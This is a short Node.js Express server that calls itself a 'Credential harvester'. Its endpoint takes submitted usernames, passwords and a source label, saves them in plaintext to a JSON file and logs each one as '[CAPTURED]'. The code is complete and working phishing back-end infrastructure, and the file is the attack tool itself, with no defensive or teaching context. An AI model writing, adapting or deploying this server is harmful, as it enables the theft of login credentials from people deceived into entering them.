const express = require('express');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware to parse JSON bodies
app.use(express.json());
// Middleware to serve static files from the 'public' directory
app.use(express.static('public'));

// Define the path for the credentials file
const CREDENTIALS_FILE = path.join(__dirname, 'data', 'credentials.json');

// Ensure the data directory exists
if (!fs.existsSync('data')) {
  fs.mkdirSync('data', { recursive: true });
}

// Initialize the credentials file if it doesn't exist
if (!fs.existsSync(CREDENTIALS_FILE)) {
  fs.writeFileSync(CREDENTIALS_FILE, '[]', 'utf8');
}

// Endpoint to submit credentials
app.post('/api/submit', (req, res) => {
  const { username, password, source } = req.body;

  if (!username || !password) {
    return res.status(400).json({ error: 'Missing username or password' });
  }

  // Read current credentials
  let credentials = [];
  try {
    credentials = JSON.parse(fs.readFileSync(CREDENTIALS_FILE, 'utf8'));
  } catch (err) {
    credentials = [];
  }

  // Add new credential with timestamp and source (optional, for debugging)
  const newCredential = {
    username,
    password,
    source: source || 'unknown',
    timestamp: new Date().toISOString()
  };

  credentials.push(newCredential);

  // Write back to file
  fs.writeFileSync(CREDENTIALS_FILE, JSON.stringify(credentials, null, 2), 'utf8');

  console.log(`[CAPTURED] ${username} from ${source || 'unknown'}`);
  res.json({ success: true, message: 'Credentials submitted successfully' });
});

// Start server
app.listen(PORT, () => {
  console.log(`Credential harvester listening on port ${PORT}`);
});